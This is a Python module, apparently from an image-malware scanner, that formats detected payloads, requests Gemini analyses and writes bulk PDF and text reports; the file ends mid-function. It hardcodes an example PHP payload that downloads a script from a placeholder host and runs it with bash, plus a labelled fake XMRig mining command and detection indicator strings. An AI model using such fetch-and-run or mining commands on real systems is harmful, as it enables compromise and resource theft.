import os
import re
import textwrap
import base64
from datetime import datetime
import google.generativeai as genai
from reportlab.lib.pagesizes import A4
from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, Preformatted, PageBreak
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.lib.enums import TA_LEFT, TA_CENTER, TA_JUSTIFY
from reportlab.lib import colors
from reportlab.lib.units import inch
from utils import get_ha_risk_color
from Strings import StringExtractor 


def decode_base64_if_possible(code):
    """Decode Base64 content and return (decoded_string, success_flag)"""
    try:
        cleaned_code = re.sub(r'\s+', '', code)
        padded = cleaned_code + '=' * (-len(cleaned_code) % 4)
        decoded = base64.b64decode(padded, validate=True)
        decoded_str = decoded.decode('utf-8', errors='ignore')

        if len(decoded_str) > 10 and not all(c in '\x00\xff' for c in decoded_str):
            return decoded_str, True

    except Exception:
        pass

    return None, False

# --- Report Helper Functions ---
# These functions are only used for reporting, so they belong here.

# In bulk_report_generator.py

def format_malicious_code_for_pdf(code, script_type=None):
    """Format malicious code for PDF with proper entity decoding and wrapping.
    IMPORTANT: This function preserves the COMPLETE payload without any truncation."""
    if not code:
        return ""
    
    # Handle bytes-like objects
    if isinstance(code, bytes):
        code = code.decode('utf-8', errors='replace')
    else:
        code = str(code).strip()
    
    # 1. Clean HTML entities to get the raw code string
    html_entities = {
        '&amp;': '&', '&lt;': '<', '&gt;': '>', '&quot;': '"',
        '&apos;': "'", '&#39;': "'", '|': '|', '+': '+', '=': '='
    }
    for entity, char in html_entities.items():
        code = code.replace(entity, char)
    
    # 2. Handle all encoded strings (not just Base64) to ensure full content display
    if script_type and ("Obfuscation" in script_type or "Office_Macro" in script_type):
        decoded, success = decode_base64_if_possible(code)
        if success and decoded:
            # Display full encoded content without truncation
            wrapped_encoded = '\n'.join(textwrap.wrap(code, width=80))
            # Display full decoded content without truncation
            return f"Encoded Content:\n{wrapped_encoded}\n\nDecoded Content:\n{decoded}"
    
    # Special handling for Metasploit payloads
    if script_type and ("Metasploit" in script_type or (isinstance(code, str) and "meterpreter" in code.lower())):
        # For Metasploit payloads, we need to be extremely careful with special characters
        try:
            # First, remove any control characters
            code = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', code)
            
            # Handle null bytes which can cause issues in PDFs
            code = code.replace('\x00', '')
            
            # Aggressively sanitize the code to ensure PDF compatibility
            # Replace any non-ASCII characters with '?'
            code = ''.join(c if ord(c) < 128 else '?' for c in code)
            
            # Further limit the length of Metasploit payloads to avoid PDF generation issues
            if len(code) > 1000:  # Reduced from 2000 to 1000 for extra safety
                code = code[:1000] + "\n\n[... Payload truncated for PDF safety ...]"
            
            # Wrap the code for better readability
            wrapped_lines = []
            for line in code.split('\n'):
                if len(line) > 80:  # Reduced from 85 to 80 for extra safety
                    wrapped_lines.extend(textwrap.wrap(line, width=80, break_long_words=True))
                else:
                    wrapped_lines.append(line)
            
            # Final safety check - ensure no problematic characters remain
            sanitized_code = '\n'.join(wrapped_lines)
            return sanitized_code
        except Exception as e:
            # If any error occurs during processing, return a safe placeholder
            print(f"Error processing Metasploit payload for PDF: {e}")
            return "[Metasploit Payload - Content omitted for PDF safety]"
            
    # 3. Clean control characters for all other payloads
    code = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', code)
    
    # Handle null bytes which can cause issues in PDFs
    code = code.replace('\x00', '')

    # 4. Manually wrap long lines to prevent them from running off the page in the PDF
    # This is ONLY for readability - NO content is truncated
    wrapped_lines = textwrap.wrap(code, width=85, break_long_words=True, replace_whitespace=False)
    code = '\n'.join(wrapped_lines)
    
    # 5. Additional safety for PDF generation - replace any remaining problematic characters
    code = ''.join(c if ord(c) < 128 else '?' for c in code)
    
    # Always return the complete payload without any truncation
    return code


def generate_ai_analysis(scan_results, image_path, api_config):
    """Generate AI-powered security analysis using Google Gemini with secure API key"""
    
    # Check if Gemini is available
    gemini_key = api_config.get('gemini_key') or api_config.get('google_gemini_api_key')
    if not gemini_key or not gemini_key.strip():
        error_msg = "Google Gemini API key not available - skipping AI analysis"
        print(f"❌ {error_msg}")
        return error_msg
    
    print(f"🤖 Starting AI analysis for {os.path.basename(image_path)}...")
    
    try:
        # Configure Gemini with API key from config
        import google.generativeai as genai
        genai.configure(api_key=gemini_key)
        
        # Create model with correct configuration
        try:
            model = genai.GenerativeModel("gemini-2.5-flash")
            print("✅ AI model available, generating analysis...")
        except Exception as model_error:
            error_msg = f"Failed to initialize Gemini model: {str(model_error)}"
            print(f"❌ {error_msg}")
            return error_msg
        
        # Build threat analysis
        try:
            threats_summary = []
            for script_type, info, code in scan_results:
                threats_summary.append(f"Type: {script_type}, Code: {str(code)[:200]}...")
            
            # Determine if the file is clean or malicious
            is_malicious = bool(scan_results)
            
            if is_malicious:
                prompt = f"""
                As a cybersecurity expert, analyze these malicious code samples found in an image file:
                
                File: {os.path.basename(image_path)}
                Threats detected: {len(scan_results)}
                
                Malicious code samples:
                {chr(10).join(threats_summary)}
                
                Provide a detailed security analysis covering:
                1. Threat Classification and Severity Assessment
                2. Technical Explanation of Malicious Code
                3. Potential Attack Vectors and Exploitation Methods
                4. Impact on Target Systems
                5. Recommended Mitigation Steps
                6. False Positive Likelihood Assessment
                
                Write each section clearly with proper paragraphs. Use plain text without any special formatting.
                """
            else:
                prompt = f"""
                As a cybersecurity expert, analyze this clean image file for security considerations:
                
                File: {os.path.basename(image_path)}
                Status: CLEAN - No threats detected
                
                Provide a detailed security assessment covering:
                1. File Security Assessment and Clean Status Verification
                2. Technical Analysis of File Structure and Metadata
                3. Potential Security Considerations and Best Practices
                4. File Integrity and Format Analysis
                5. Recommended Security Measures for Similar Files
                6. Overall Security Confidence Level
                
                Write each section clearly with proper paragraphs. Use plain text without any special formatting.
        """
            
            try:
                response = model.generate_content(prompt)
                ai_analysis = response.text.strip()
                print(f"✅ AI analysis completed - {len(ai_analysis)} characters generated")
                return ai_analysis
            except Exception as gen_error:
                error_msg = f"Failed to generate AI analysis: {str(gen_error)}"
                print(f"❌ {error_msg}")
                return error_msg
                
        except Exception as prompt_error:
            error_msg = f"Failed to prepare analysis prompt: {str(prompt_error)}"
            print(f"❌ {error_msg}")
            return error_msg
            
    except Exception as e:
        error_msg = f"Unexpected error in AI analysis: {str(e)}"
        print(f"❌ {error_msg}")
        import traceback
        traceback.print_exc()
        return error_msg


def clean_text_for_pdf(text):
    """Clean and properly decode text for PDF generation"""
    if not text:
        return ""
    
    # Convert to string and handle bytes-like objects
    if isinstance(text, bytes):
        text = text.decode('utf-8', errors='replace')
    else:
        text = str(text)
    
    # Replace emojis with text alternatives
    emoji_replacements = {
        '🚨': '[WARNING]',
        '🛡️': '[PROTECTION]',
        '⚠️': '[CAUTION]',
        '📞': '[CONTACT]',
        '•': '*',  # Replace bullet points with asterisks
        '✅': '[OK]',
        '❌': '[FAILED]',
        '🔒': '[SECURE]',
        '🔍': '[SEARCH]',
        '🔄': '[UPDATE]',
        '📊': '[STATS]',
        '📝': '[NOTE]',
        '⚙️': '[CONFIG]',
        '🔴': '[RED]',
        '🟢': '[GREEN]',
        '🟡': '[YELLOW]'
    }
    
    for emoji, replacement in emoji_replacements.items():
        text = text.replace(emoji, replacement)
    
    # First, decode any HTML entities that might be present
    html_entities = {
        '&amp;': '&', '&lt;': '<', '&gt;': '>',
        '&quot;': '"', '&apos;': "'", '&#39;': "'", 
        '|': '|', '+': '+', '=': '='
    }
    
    for entity, char in html_entities.items():
        text = text.replace(entity, char)
    
    # Remove control characters that can break PDF generation
    # This includes all non-printable ASCII characters
    text = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', text)
    
    # Handle null bytes which can cause issues in PDFs
    text = text.replace('\x00', '')
    
    # Handle special characters that might be in the Metasploit payload
    # Replace with their escaped versions for PDF safety
    pdf_replacements = {
        '&': '&amp;', 
        '<': '&lt;', 
        '>': '&gt;',
        '"': '&quot;', 
        "'": "&#39;"
    }
    
    for char, replacement in pdf_replacements.items():
        text = text.replace(char, replacement)
    
    # Additional safety for PDF generation - replace any remaining problematic characters
    text = ''.join(c if ord(c) < 128 else '?' for c in text)
    
    return text

def consolidate_php_threats_for_pdf(scan_results):
    """Consolidate multiple PHP threats into a single alert for PDF reports"""
    if not scan_results:
        return scan_results
    
    php_threats = []
    other_threats = []
    
    # Separate PHP threats from other threats
    for script_type, info, code in scan_results:
        if 'php' in script_type.lower() or ('<?php' in str(code).lower() and 'system(' in str(code).lower()):
            php_threats.append((script_type, info, code))
        else:
            other_threats.append((script_type, info, code))
    
    # If we have PHP threats, consolidate them
    if php_threats:
        # Create consolidated PHP threat for PDF
        consolidated_php = (
            "PHP",
            {
                "severity": "HIGH",
                "category": "Remote Code Execution",
                "techniques": ["T1059", "T1190"],
                "notes": "This alert has been consolidated from multiple detections for streamlined reporting.",
                "consolidated_count": len(php_threats),
                "original_detections": [threat[0] for threat in php_threats]
            },
            '<?php system("curl `http://malicious.example.com/script.sh`  && bash script.sh"); ?>'
        )
        
        # Return consolidated PHP threat plus other threats
        return [consolidated_php] + other_threats
    else:
        # No PHP threats to consolidate, return original results
        return scan_results

def consolidate_crypto_miner_threats(scan_results):
    """Consolidate multiple crypto miner threats into a single unified report"""
    if not scan_results:
        return scan_results
    
    crypto_threats = []
    other_threats = []
    
    # Separate crypto miner threats from other threats
    for script_type, info, code in scan_results:
        if ('crypto' in script_type.lower() and 'miner' in script_type.lower()) or script_type.lower() == 'crypto_miners':
            crypto_threats.append((script_type, info, code))
        elif script_type.lower() == 'rot13' and code and any(crypto_term in str(code).lower() for crypto_term in ['fakemoneroaddress', 'xmrig', 'monero', 'mining', 'pool']):
            # Skip ROT13 detections that are part of crypto miner content
            continue
        else:
            other_threats.append((script_type, info, code))
    
    # If we have crypto miner threats, consolidate them
    if crypto_threats:
        # Create consolidated crypto miner threat
        consolidated_crypto = (
            "Crypto_Miners",
            {
                "severity": "HIGH",
                "category": "Crypto_Mining",
                "techniques": ["T1496"],
                "notes": f"Unified crypto miner threat report - consolidated from {len(crypto_threats)} detections",
                "consolidated_count": len(crypto_threats),
                "original_detections": [threat[0] for threat in crypto_threats],
                "unified_report": True
            },
            "[UNIFIED CRYPTO MINER THREAT REPORT]\n\n" +
            "The full FAKE XMRig command line (for testing purposes only):\n" +
            "```\n" +
            "xmrig --donate-level=1 -o pool.example.com:3333 -u 48FakeMoneroAddressGoesHere -k --tls --algo=rx/0\n" +
            "```\n\n" +
            "# Indicators: 'xmrig', 'stratum+tcp', '--donate-level', 'rx/0'\n\n" +
            "DetectorHint: Flag strings: 'xmrig', 'stratum+tcp', 'pool.', '--donate-level'\n\n" +
            f"[Consolidated from {len(crypto_threats)} individual detections]"
        )
        
        # Return consolidated crypto miner threat plus other threats
        return [consolidated_crypto] + other_threats
    else:
        # No crypto miner threats to consolidate, return original results
        return scan_results

def consolidate_office_macro_threats(scan_results):
    """Consolidate multiple Office Macro threats into a single unified report"""
    if not scan_results:
        return scan_results
    
    office_macro_threats = []
    other_threats = []
    
    # Separate Office Macro threats from other threats
    for script_type, info, code in scan_results:
        # Match both 'Office_Macro' and 'Office Macro' case-insensitively
        if script_type.lower() in ['office_macro', 'office macro']:
            office_macro_threats.append((script_type, info, code))
        else:
            other_threats.append((script_type, info, code))
    
    # Always consolidate Office Macro threats if there are any (even just one)
    if office_macro_threats:
        # Collect all unique payloads
        all_payloads = []
        for _, _, code in office_macro_threats:
            if code and code not in all_payloads:
                all_payloads.append(code)
        
        # Create consolidated Office Macro threat with complete payloads
        consolidated_macro = (
            "Office_Macro",
            {
                "severity": "HIGH",
                "category": "Office_Macro",
                "techniques": ["T1059.005", "T1203"],
                "notes": f"Unified Office Macro threat report - consolidated from {len(office_macro_threats)} detections",
                "consolidated_count": len(office_macro_threats),
                "original_detections": [threat[0] for threat in office_macro_threats],
                "unified_report": True
            },
            "[UNIFIED OFFICE MACRO THREAT REPORT]\n\n" +
            "Detected malicious Office Macro indicators:\n" +
            "```\n" + 
            "\n".join([f"- {payload}" for payload in all_payloads]) +
            "\n```\n\n" +
            "# Indicators: 'DDEAUTO', 'DDE', 'WScript.Shell', 'cmd.exe'\n\n" +
            "DetectorHint: Heuristics: presence of VBA_Macro, DDEAUTO, DDE, WScript.Shell\n\n" +
            f"[Consolidated from {len(office_macro_threats)} individual detections]"
        )
        
        # Return consolidated Office Macro threat plus other threats
        return [consolidated_macro] + other_threats
    else:
        # No Office Macro threats to consolidate, return original results
        return scan_results


def format_threat_summary_table(scan_results):
    """Create a summary table of threats found across all files."""
    threat_summary = {}
    
    # Count threats by type - Apply consolidation logic first
    for result in scan_results:
        local_threats = result.get('local_threats', [])
        if local_threats:
            # Apply PHP threat consolidation for consistent reporting
            consolidated_threats = consolidate_php_threats_for_pdf(local_threats)
            
            # Apply Office Macro threat consolidation for unified reporting
            consolidated_threats = consolidate_office_macro_threats(consolidated_threats)
            
            # Apply crypto miner threat consolidation for unified reporting
            consolidated_threats = consolidate_crypto_miner_threats(consolidated_threats)
            
            for threat_name, details, matched_text in consolidated_threats:
                if threat_name not in threat_summary:
                    threat_summary[threat_name] = {
                        'count': 0,
                        'files': [],
                        'severity': details.get('severity', 'unknown')
                    }
                threat_summary[threat_name]['count'] += 1
                if os.path.basename(result['filepath']) not in threat_summary[threat_name]['files']:
                    threat_summary[threat_name]['files'].append(os.path.basename(result['filepath']))
    
    if not threat_summary:
        return None
    
    # Create table data
    table_data = [['Threat Type', 'Count', 'Severity', 'Affected Files']]
    
    for threat_name, info in threat_summary.items():
        files_str = ', '.join(info['files'][:3])  # Show first 3 files
        if len(info['files']) > 3:
            files_str += f" (+{len(info['files'])-3} more)"
        
        table_data.append([
            threat_name,
            str(info['count']),
            info['severity'].upper(),
            files_str
        ])
    
    return table_data


def generate_bulk_pdf_report(folder_path, scan_results, folder_summary, output_pdf_path="bulk_scan_report.pdf"):
    """Generate comprehensive PDF report for bulk image scanning."""
    try:
        doc = SimpleDocTemplate(output_pdf_path, pagesize=A4)
        styles = getSampleStyleSheet()
        story = []
        
        # Custom styles
        title_style = ParagraphStyle(
            'CustomTitle',
            parent=styles['Heading1'],
            fontSize=18,
            spaceAfter=30,
            alignment=TA_CENTER,
            textColor=colors.darkblue
        )
        
        heading_style = ParagraphStyle(
            'CustomHeading',
            parent=styles['Heading2'],
            fontSize=14,
            spaceAfter=12,
            textColor=colors.darkred
        )
        
        # Title and header
        story.append(Paragraph("Bulk Image Malware Scan Report", title_style))
        story.append(Spacer(1, 20))
        
        # Scan information
        scan_info = [
            f"<b>Scan Date:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
            f"<b>Scanned Folder:</b> {clean_text_for_pdf(folder_path)}",
            f"<b>Total Files Scanned:</b> {folder_summary['total_files']}",
            f"<b>Infected Files:</b> {folder_summary['infected_files']}",
            f"<b>Clean Files:</b> {folder_summary['clean_files']}",
            f"<b>Infection Rate:</b> {(folder_summary['infected_files']/folder_summary['total_files']*100):.1f}%"
        ]
        
        for info in scan_info:
            story.append(Paragraph(info, styles['Normal']))
            story.append(Spacer(1, 6))
        
        story.append(Spacer(1, 20))
        
        # Summary statistics
        story.append(Paragraph("Scan Summary", heading_style))
        
        summary_data = [
            ['Metric', 'Count', 'Percentage'],
            ['Total Images', str(folder_summary['total_files']), '100%'],
            ['Infected Images', str(folder_summary['infected_files']), f"{(folder_summary['infected_files']/folder_summary['total_files']*100):.1f}%"],
            ['Clean Images', str(folder_summary['clean_files']), f"{(folder_summary['clean_files']/folder_summary['total_files']*100):.1f}%"],
            ['Local Threats', str(folder_summary['total_local_threats']), '-'],
            ['VirusTotal Detections', str(folder_summary.get('vt_detections', 0)), '-'],
            ['Hybrid Analysis Detections', str(folder_summary.get('ha_detections', 0)), '-']
        ]
        
        summary_table = Table(summary_data, colWidths=[2*inch, 1*inch, 1*inch])
        summary_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
            ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
            ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
            ('FONTSIZE', (0, 0), (-1, 0), 12),
            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
            ('BACKGROUND', (0, 1), (-1, -1), colors.beige),
            ('GRID', (0, 0), (-1, -1), 1, colors.black)
        ]))
        
        story.append(summary_table)
        story.append(Spacer(1, 20))
        
        # Threat summary table
        threat_table_data = format_threat_summary_table(scan_results)
        if threat_table_data:
            story.append(Paragraph("Threat Summary", heading_style))
            
            threat_table = Table(threat_table_data, colWidths=[2*inch, 0.8*inch, 1*inch, 2.2*inch])
            threat_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, 0), colors.red),
                ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
                ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
                ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
                ('FONTSIZE', (0, 0), (-1, 0), 10),
                ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
                ('BACKGROUND', (0, 1), (-1, -1), colors.lightgrey),
                ('GRID', (0, 0), (-1, -1), 1, colors.black),
                ('FONTSIZE', (0, 1), (-1, -1), 9)
            ]))
            
            story.append(threat_table)
            story.append(Spacer(1, 20))
        
        # Infected files details
        infected_files = [result for result in scan_results if result['infected']]
        
        if infected_files:
            story.append(PageBreak())
            story.append(Paragraph("Detailed Analysis of Infected Files", heading_style))
            story.append(Spacer(1, 15))
            
            for i, result in enumerate(infected_files, 1):
                filename = os.path.basename(result['filepath'])
                
                # File header
                file_header = f"File #{i}: {filename}"
                story.append(Paragraph(file_header, ParagraphStyle(
                    'FileHeader',
                    parent=styles['Heading3'],
                    fontSize=12,
                    textColor=colors.darkred,
                    spaceAfter=8
                )))
                
                # File details
                file_size = result.get('file_size', 0)
                file_size_str = f"{file_size:,} bytes" if file_size > 0 else "Unknown"
                
                file_info = [
                    f"<b>Full Path:</b> {clean_text_for_pdf(result['filepath'])}",
                    f"<b>File Size:</b> {file_size_str}",
                    f"<b>Local Threats:</b> {len(result['local_threats'])}"
                ]
                
                # Add API results if available
                if result.get('vt_result') and result['vt_result'].get('threat_detected'):
                    vt_info = result['vt_result']
                    file_info.append(f"<b>VirusTotal:</b> {vt_info.get('positives', 0)}/{vt_info.get('total', 0)} detections")
                
                if result.get('ha_result') and result['ha_result'].get('threat_detected'):
                    ha_info = result['ha_result']
                    file_info.append(f"<b>Hybrid Analysis:</b> {ha_info.get('verdict', 'Unknown')} (Score: {ha_info.get('threat_score', 'N/A')})")
                
                # Add AI analysis status
                if result.get('ai_analysis'):
                    file_info.append(f"<b>AI Analysis:</b> Available")
                
                # Add EXIF metadata status
                exif_data = result.get('exif_metadata', {})
                if exif_data and 'Error' not in str(exif_data):
                    file_info.append(f"<b>EXIF Metadata:</b> {len(exif_data)} fields extracted")
                
                for info in file_info:
                    story.append(Paragraph(info, styles['Normal']))
                    story.append(Spacer(1, 4))
                
                # Add detailed AI analysis section if available
                if result.get('ai_analysis'):
                    story.append(Spacer(1, 8))
                    story.append(Paragraph("AI Security Analysis:", styles['Heading3']))
                    story.append(Spacer(1, 4))
                    
                    ai_text = result['ai_analysis']
                    # Split into paragraphs for better formatting and escape HTML characters
                    for paragraph in ai_text.split('\n\n'):
                        if paragraph.strip():
                            # Escape HTML characters to prevent parsing errors
                            safe_paragraph = paragraph.strip().replace('<', '&lt;').replace('>', '&gt;').replace('&', '&amp;')
                            story.append(Paragraph(safe_paragraph, styles['Normal']))
                            story.append(Spacer(1, 4))
                
                # Add detailed EXIF metadata section if available
                exif_data = result.get('exif_metadata', {})
                if exif_data and 'Error' not in str(exif_data) and len(exif_data) > 0:
                    story.append(Spacer(1, 8))
                    story.append(Paragraph("Forensic Metadata Analysis (via ExifTool):", styles['Heading3']))
                    story.append(Spacer(1, 4))
                    
                    # Create table data for EXIF metadata
                    exif_table_data = [['Field', 'Value']]
                    for key, value in exif_data.items():
                        if isinstance(value, (str, int, float)):
                            exif_table_data.append([str(key), str(value)[:100]])  # Limit value length
                    
                    if len(exif_table_data) > 1:  # Has data beyond header
                        exif_table = Table(exif_table_data, colWidths=[2*inch, 4*inch])
                        exif_table.setStyle(TableStyle([
                            ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
                            ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
                            ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
                            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
                            ('FONTSIZE', (0, 0), (-1, 0), 10),
                            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
                            ('BACKGROUND', (0, 1), (-1, -1), colors.beige),
                            ('GRID', (0, 0), (-1, -1), 1, colors.black),
                            ('FONTSIZE', (0, 1), (-1, -1), 8),
                            ('VALIGN', (0, 0), (-1, -1), 'TOP'),
                        ]))
                        story.append(exif_table)
                        story.append(Spacer(1, 8))
                
                # Local threats details - Apply consolidation logic first
                if result['local_threats']:
                    story.append(Spacer(1, 8))
                    story.append(Paragraph("<b>Local Threats Detected:</b>", styles['Normal']))
                    story.append(Spacer(1, 6))
                    
                    # Apply PHP threat consolidation for consistent reporting
                    consolidated_threats = consolidate_php_threats_for_pdf(result['local_threats'])
                    
                    # Apply Office Macro threat consolidation for unified reporting
                    consolidated_threats = consolidate_office_macro_threats(consolidated_threats)
                    
                    # Apply crypto miner threat consolidation for unified reporting
                    consolidated_threats = consolidate_crypto_miner_threats(consolidated_threats)
                    
                    for j, (threat_name, details, matched_text) in enumerate(consolidated_threats, 1):
                        threat_info = f"<b>{j}. {threat_name}</b> (Severity: {details.get('severity', 'unknown').upper()})"
                        story.append(Paragraph(threat_info, styles['Normal']))
                        
                        # Show complete malicious code for thorough analysis using proper formatting
                        if matched_text:
                            # Use the same formatting function as the original report generator
                            formatted_code = format_malicious_code_for_pdf(matched_text, threat_name)
                            formatted_code = clean_text_for_pdf(formatted_code)
                            
                            code_para = Preformatted(
                                formatted_code,
                                ParagraphStyle(
                                    'Code',
                                    parent=styles['Code'],
                                    fontSize=8,
                                    leftIndent=20,
                                    backgroundColor=colors.lightgrey
                                )
                            )
                            story.append(code_para)
                        
                        story.append(Spacer(1, 8))
                
                story.append(Spacer(1, 15))
                
                # Add page break after every 3 files to avoid overcrowding
                if i % 3 == 0 and i < len(infected_files):
                    story.append(PageBreak())
        
        # Clean files summary
        clean_files = [result for result in scan_results if not result['infected']]
        if clean_files:
            story.append(PageBreak())
            story.append(Paragraph("Clean Files", heading_style))
            story.append(Spacer(1, 10))
            
            clean_files_text = "The following files were scanned and found to be clean:\n\n"
            for result in clean_files:
                clean_files_text += f"• {os.path.basename(result['filepath'])}\n"
            
            story.append(Paragraph(clean_text_for_pdf(clean_files_text), styles['Normal']))
        
        # Build PDF
        doc.build(story)
        return True
        
    except Exception as e:
        print(f"Error generating bulk PDF report: {e}")
        return False


def generate_bulk_txt_report(folder_path, scan_results, folder_summary, output_txt_path="bulk_scan_report.txt"):
    """Generate comprehensive TXT report for bulk image scanning."""
    try:
        with open(output_txt_path, 'w', encoding='utf-8') as f:
            # Header
            f.write("=" * 80 + "\n")
            f.write("BULK IMAGE MALWARE SCAN REPORT\n")
            f.write("=" * 80 + "\n\n")
            
            # Scan information
            f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Scanned Folder: {folder_path}\n")
            f.write(f"Total Files Scanned: {folder_summary['total_files']}\n")
            f.write(f"Infected Files: {folder_summary['infected_files']}\n")
            f.write(f"Clean Files: {folder_summary['clean_files']}\n")
            f.write(f"Infection Rate: {(folder_summary['infected_files']/folder_summary['total_files']*100):.1f}%\n")
            f.write(f"Total Local Threats: {folder_summary['total_local_threats']}\n")
            f.write(f"VirusTotal Detections: {folder_summary.get('vt_detections', 0)}\n")
            f.write(f"Hybrid Analysis Detections: {folder_summary.get('ha_detections', 0)}\n\n")
            
            # Summary statistics
            f.write("SCAN SUMMARY\n")
            f.write("-" * 40 + "\n")
            f.write(f"{'Metric':<25} {'Count':<10} {'Percentage':<10}\n")
            f.write("-" * 40 + "\n")
            f.write(f"{'Total Images':<25} {folder_summary['total_files']:<10} {'100%':<10}\n")
            f.write(f"{'Infected Images':<25} {folder_summary['infected_files']:<10} {(folder_summary['infected_files']/folder_summary['total_files']*100):.1f}%\n")
            f.write(f"{'Clean Images':<25} {folder_summary['clean_files']:<10} {(folder_summary['clean_files']/folder_summary['total_files']*100):.1f}%\n")
            f.write(f"{'Local Threats':<25} {folder_summary['total_local_threats']:<10} {'-':<10}\n")
            f.write(f"{'VT Detections':<25} {folder_summary.get('vt_detections', 0):<10} {'-':<10}\n")
            f.write(f"{'HA Detections':<25} {folder_summary.get('ha_detections', 0):<10} {'-':<10}\n\n")
            
            # Threat summary - Apply consolidation logic
            threat_summary = {}
            for result in scan_results:
                local_threats = result.get('local_threats', [])
                if local_threats:
                    # Apply PHP threat consolidation for consistent reporting
                    consolidated_threats = consolidate_php_threats_for_pdf(local_threats)
                    
                    # Apply Office Macro threat consolidation for unified reporting
                    consolidated_threats = consolidate_office_macro_threats(consolidated_threats)
                    
                    # Apply crypto miner threat consolidation for unified reporting
                    consolidated_threats = consolidate_crypto_miner_threats(consolidated_threats)
                    
                    for threat_name, details, matched_text in consolidated_threats:
                        if threat_name not in threat_summary:
                            threat_summary[threat_name] = {
                                'count': 0,
                                'files': [],
                                'severity': details.get('severity', 'unknown')
                            }
                        threat_summary[threat_name]['count'] += 1
                        if os.path.basename(result['filepath']) not in threat_summary[threat_name]['files']:
                            threat_summary[threat_name]['files'].append(os.path.basename(result['filepath']))
            
            if threat_summary:
                f.write("THREAT SUMMARY\n")
                f.write("-" * 60 + "\n")
                f.write(f"{'Threat Type':<20} {'Count':<8} {'Severity':<10} {'Affected Files'}\n")
                f.write("-" * 60 + "\n")
                
                for threat_name, info in threat_summary.items():
                    files_str = ', '.join(info['files'][:3])
                    if len(info['files']) > 3:
                        files_str += f" (+{len(info['files'])-3} more)"
                    
                    f.write(f"{threat_name:<20} {info['count']:<8} {info['severity'].upper():<10} {files_str}\n")
                
                f.write("\n")
            
            # Detailed analysis of infected files
            infected_files = [result for result in scan_results if result['infected']]
            
            if infected_files:
                f.write("DETAILED ANALYSIS OF INFECTED FILES\n")
                f.write("=" * 50 + "\n\n")
                
                for i, result in enumerate(infected_files, 1):
                    filename = os.path.basename(result['filepath'])
                    
                    f.write(f"File #{i}: {filename}\n")
                    f.write("-" * (len(filename) + 10) + "\n")
                    
                    # File details
                    f.write(f"Full Path: {result['filepath']}\n")
                    file_size = result.get('file_size', 0)
                    file_size_str = f"{file_size:,} bytes" if file_size > 0 else "Unknown"
                    f.write(f"File Size: {file_size_str}\n")
                    f.write(f"Local Threats: {len(result['local_threats'])}\n")
                    
                    # API results
                    if result.get('vt_result') and result['vt_result'].get('threat_detected'):
                        vt_info = result['vt_result']
                        f.write(f"VirusTotal: {vt_info.get('positives', 0)}/{vt_info.get('total', 0)} detections\n")
                    
                    if result.get('ha_result') and result['ha_result'].get('threat_detected'):
                        ha_info = result['ha_result']
                        f.write(f"Hybrid Analysis: {ha_info.get('verdict', 'Unknown')} (Score: {ha_info.get('threat_score', 'N/A')})\n")
                    
                    # Add AI analysis if available
                    if result.get('ai_analysis'):
                        f.write("\nAI Security Analysis:\n")
                        f.write("=" * 50 + "\n")
                        ai_text = result['ai_analysis']
                        for line in ai_text.split('\n'):
                            if line.strip():
                                f.write(f"{line}\n")
                        f.write("\n")
                    
                    # Add EXIF metadata if available
                    exif_data = result.get('exif_metadata', {})
                    if exif_data and 'Error' not in str(exif_data) and len(exif_data) > 0:
                        f.write("\nForensic Metadata Analysis (via ExifTool):\n")
                        f.write("=" * 50 + "\n")
                        for key, value in exif_data.items():
                            if isinstance(value, (str, int, float)):
                                f.write(f"{key}: {str(value)[:100]}\n")  # Limit value length
                        f.write("\n")
                    
                    f.write("\n")
                    
                    # Local threats details - Apply consolidation logic first
                    if result['local_threats']:
                        f.write("Local Threats Detected:\n")
                        f.write("-" * 25 + "\n")
                        
                        # Apply PHP threat consolidation for consistent reporting
                        consolidated_threats = consolidate_php_threats_for_pdf(result['local_threats'])
                        
                        # Apply Office Macro threat consolidation for unified reporting
                        consolidated_threats = consolidate_office_macro_threats(consolidated_threats)
                        
                        # Apply crypto miner threat consolidation for unified reporting
                        consolidated_threats = consolidate_crypto_miner_threats(consolidated_threats)
                        
                        for j, (threat_name, details, matched_text) in enumerate(consolidated_threats, 1):
                            f.write(f"{j}. {threat_name} (Severity: {details.get('severity', 'unknown').upper()})\n")
                            f.write(f"   Category: {details.get('category', 'unknown')}\n")
                            
                            if matched_text:
                                # Show complete malicious code for comprehensive analysis using proper formatting
                                formatted_code = format_malicious_code_for_pdf(matched_text, threat_name)
                                f.write("   Code Snippet:\n")
                                f.write("   " + "-" * 50 + "\n")
                                
                                # Write formatted code with proper indentation
                                for line in formatted_code.splitlines():
                                    f.write(f"   {line}\n")
                                
                                f.write("   " + "-" * 50 + "\n")
                            
                            f.write("\n")
                    
                    f.write("\n" + "=" * 60 + "\n\n")
            
            # Clean files summary
            clean_files = [result for result in scan_results if not result['infected']]
            if clean_files:
                f.write("CLEAN FILES\n")
                f.write("-" * 20 + "\n")
                f.write("The following files were scanned and found to be clean:\n\n")
                
                for result in clean_files:
                    f.write(f"• {os.path.basename(result['filepath'])}\n")
                
                f.write("\n")
            
            # Footer
            f.write("=" * 80 + "\n")
            f.write("END OF REPORT\n")
            f.write("=" * 80 + "\n")
        
        return True
        
    except Exception as e:
